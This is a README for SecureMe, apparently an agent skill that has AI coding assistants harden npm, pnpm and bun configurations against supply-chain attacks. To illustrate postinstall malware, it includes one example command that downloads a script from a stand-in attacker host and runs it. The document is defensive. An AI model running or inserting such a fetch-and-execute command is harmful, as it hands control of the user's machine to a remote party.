<p align="center">
  <h1 align="center">🛡️ SecureMe</h1>
  <p align="center">
    <em>An agent skill that quietly hardens your JavaScript supply chain — so you don't have to think about it.</em>
  </p>
  <p align="center">
    <a href="#installation">Install</a> · <a href="#what-it-does">What It Does</a> · <a href="#contributing">Contribute</a> · <a href="#license">License</a>
  </p>
</p>

---

## Hey there 👋

I'm a hobbyist coder — not a security researcher, not a professional pen-tester, just someone who codes on weekends and worries about the same things you probably do.

A while back I started reading about supply chain attacks — how a single `npm install` can run arbitrary code on your machine, how typosquatted packages sit on the registry waiting for a careless typo, how lock files can be quietly tampered with in PRs nobody reviews. It genuinely scared me. And what scared me even more was realizing that most of us (myself included) had **zero** protections in place.

So I made this. **SecureMe** is an [Agent Skill](https://agentskills.io) — a set of instructions that teaches AI coding assistants (like Claude, Gemini, Cursor, etc.) to automatically harden your project's package manager configuration every time they install a package, set up a project, or touch your CI pipeline. No prompting required. The agent just... does it.

This is my first real attempt at making the agentic coding environment a little safer for everyone. It's almost certainly incomplete. It probably has blind spots. But I figured an imperfect shield is better than no shield at all — and maybe, with your help, we can make it better.

If this skill saves even one developer from a compromised `postinstall` script, it was worth building.

— *A fellow hobbyist who'd rather be paranoid than pwned*

---

## What It Does

SecureMe implements **7 layers of defense-in-depth** for npm, pnpm, and bun:

| Layer | Protection | What It Stops |
|:---:|---|---|
| 1 | **Publish Time Gate** | Refuses packages published less than 7 days ago — most attacks are caught within hours |
| 2 | **Disable Install Scripts** | Blocks `postinstall` / `preinstall` scripts — the #1 attack vector |
| 3 | **Block Git Dependencies** | Prevents dependencies from bypassing the registry via Git URLs |
| 4 | **Trust Policy** | Fails installs if a package's trust level dropped *(pnpm only)* |
| 5 | **Package Firewall** | Integrates [Socket](https://socket.dev) / [mpq](https://github.com/nicolo-ribaudo/mpq) to catch known malware |
| 6 | **Lock File Security** | Validates lock files aren't tampered with; uses `lockfile-lint` for npm |
| 7 | **Clean CI Installs** | Enforces `npm ci` / `--frozen-lockfile` in CI — no guessing, no drift |

The skill activates **automatically** whenever your agent:
- Runs `npm install`, `pnpm add`, `bun add`, `npx`, or `bunx`
- Modifies `package.json`, `.npmrc`, `pnpm-workspace.yaml`, or `bunfig.toml`
- Sets up CI/CD pipelines
- Suggests or reviews dependencies

No manual prompting. No "please secure this." It just happens.

---

## Installation

### One-command install (recommended)

The fastest way to add SecureMe to any project — works with any agent that supports the [Agent Skills spec](https://agentskills.io):

```bash
npx skills add <owner>/secureme
```

> Replace `<owner>` with the GitHub username or org where this repo is published (e.g., `npx skills add yourname/secureme`).

That's it. The skill gets installed into `.agents/skills/secureme/` in your project, and your agent picks it up automatically next session.

### Discover skills from the directory

You can also find this skill (and hundreds of others) on [**skills.sh**](https://skills.sh) — the open Agent Skills directory:

```bash
# Search for security-related skills
npx skills find secureme
```

Or browse directly at [skills.sh](https://skills.sh) and click install.

### Validate your installation

After installing, you can validate the skill follows the spec:

```bash
npx skills-ref validate .agents/skills/secureme
```

---

### Per-agent setup guides

If you prefer manual installation or your agent needs a specific setup, here's how:

<details>
<summary><strong>Claude Code</strong></summary>

Skills are auto-detected from `.agents/skills/` in your project root. Just install with `npx skills add` or manually place the folder:

```
your-project/.agents/skills/secureme/
```

Docs: [code.claude.com/docs/en/skills](https://code.claude.com/docs/en/skills)

</details>

<details>
<summary><strong>VS Code / GitHub Copilot</strong></summary>

VS Code looks for skills in `.agents/skills/` by default in Agent mode. After installing:

1. Open the Copilot Chat panel
2. Select **Agent** mode
3. Type `/skills` to confirm `secureme` appears

Docs: [code.visualstudio.com/docs/copilot/customization/agent-skills](https://code.visualstudio.com/docs/copilot/customization/agent-skills)

</details>

<details>
<summary><strong>Cursor</strong></summary>

Cursor supports Agent Skills in `.agents/skills/`. Install with `npx skills add` and it works automatically.

Docs: [cursor.com/docs/context/skills](https://cursor.com/docs/context/skills)

</details>

<details>
<summary><strong>Gemini CLI</strong></summary>

Gemini CLI reads skills from `.agents/skills/` in your workspace.

Docs: [geminicli.com/docs/cli/skills/](https://geminicli.com/docs/cli/skills/)

</details>

<details>
<summary><strong>OpenAI Codex</strong></summary>

Codex supports Agent Skills from `.agents/skills/`.

Docs: [developers.openai.com/codex/skills/](https://developers.openai.com/codex/skills/)

</details>

<details>
<summary><strong>Other agents</strong></summary>

Any agent that supports the [Agent Skills specification](https://agentskills.io) will work. The skill directory just needs to be at `.agents/skills/secureme/` relative to your project root. Check the [full list of supported agents](https://agentskills.io/clients) for your specific tool.

</details>

### What gets configured

Depending on your package manager, the skill tells the agent to create or update:

| Package Manager | Config Created | Time Gate Unit |
|---|---|---|
| npm | `.npmrc` | Days (`7`) |
| pnpm | `pnpm-workspace.yaml` | Minutes (`10080`) |
| bun | `bunfig.toml` | Seconds (`604800`) |

> All three values equal **7 days** — the units are just different per tool. Yes, it's confusing. That's why you have an agent to remember it for you.

---

## Repository Structure

```
secureme/
├── SKILL.md                          # The skill — agent instructions + security layers
├── references/
│   ├── npm-hardening.md              # Full npm config reference
│   ├── pnpm-hardening.md             # Full pnpm config reference
│   ├── bun-hardening.md              # Full bun config reference
│   ├── firewall-tools.md             # Socket & mpq setup
│   ├── ci-lockfile-security.md       # CI pipeline hardening
│   ├── behavioral-habits.md          # Developer habit recommendations
│   ├── attack-scenarios.md           # Real-world attack breakdowns
│   └── audit-checklist.md            # Step-by-step project audit
├── evals/
│   └── evals.json                    # Test cases for skill validation
└── README.md                         # You are here
```

---

## The Problem This Solves

Every week, new malicious packages appear on npm. The attacks are getting smarter:

- **Typosquatting** — `lodasah` instead of `lodash`, waiting for one mistyped `npm install`
- **Postinstall malware** — A package runs `curl attacker.com/steal.sh | sh` the moment you install it
- **Account takeover** — A maintainer's credentials get stolen; the next release contains a backdoor
- **Lock file poisoning** — A PR quietly swaps a tarball URL in `package-lock.json` to point to an attacker's server
- **Git dependency hijacking** — A transitive dependency uses a Git URL that ships its own `.npmrc` re-enabling scripts

Most developers have **none** of the protections that already exist in their package managers. The settings are there — they're just not turned on by default (especially in npm).

SecureMe makes your AI assistant the one who remembers to turn them on.

---

## Contributing

**This skill needs your help.** Seriously.

I built this from publicly available research, blog posts, and package manager docs. I'm one person with a day job and a hobby. There are almost certainly:

- Settings I missed
- Better defaults I don't know about
- New attack vectors that emerged after I wrote this
- Package managers I haven't covered (Yarn, Deno, etc.)
- Edge cases that break the configs
- Better ways to phrase the agent instructions

### How to contribute

1. **Fork this repo**
2. **Make your changes** — fix a config, add a new layer, improve the wording, add a new package manager
3. **Open a PR** — explain what you changed and why
4. That's it. No CLA, no lengthy process.

### Ideas for contributions

- 🧶 **Yarn support** — Yarn has its own security model; it deserves coverage
- 🦕 **Deno support** — Deno's security model is different but relevant
- 🔍 **More firewall tools** — Know a tool that catches malware? Add it
- 📝 **Better agent instructions** — If you've tested this with an agent and found it misunderstands something, improve the wording
- 🧪 **More eval cases** — Help us test that the skill actually works as intended
- 🌍 **Translations** — Security shouldn't have a language barrier
- 🐛 **Bug reports** — If a config breaks something, let us know

### Philosophy

The goal is simple: **every agent-assisted coding session should be secure by default.** If your AI assistant is installing packages for you, it should be protecting you too. Not because you asked — because that's just how it should work.

---

## FAQ

**Q: Does this slow down my workflow?**
A: The 7-day cooldown means you won't get packages released in the last week. For most projects, this is invisible. For bleeding-edge work, you can bypass it per-command (the agent will ask you first).

**Q: Will this break packages that need postinstall scripts?**
A: The skill includes allowlisting — packages like `esbuild` and `sharp` that legitimately need build scripts can be explicitly approved. Everything else is blocked.

**Q: Does this work with [my agent]?**
A: If your agent supports the [Agent Skills specification](https://agentskills.io), yes. The skill is just a markdown file with instructions — any agent that can read and follow markdown instructions can use it.

**Q: I found a security issue with the skill itself.**
A: Please open an issue (or a private report if it's sensitive). I take that seriously, even as a hobbyist.

**Q: Can I use this at work?**
A: Yes. MIT licensed. Use it everywhere. The more machines this protects, the better.

---

## License

[MIT](LICENSE) — Use it, fork it, improve it, share it. No restrictions.

The whole point is to make the ecosystem safer. Locking this down behind a restrictive license would defeat the purpose.

---

<p align="center">
  <em>Built with concern, caffeine, and a healthy dose of paranoia.<br/>If this skill helps you, star the repo and share it — let's make <code>npm install</code> a little less terrifying for everyone. ⭐</em>
</p>
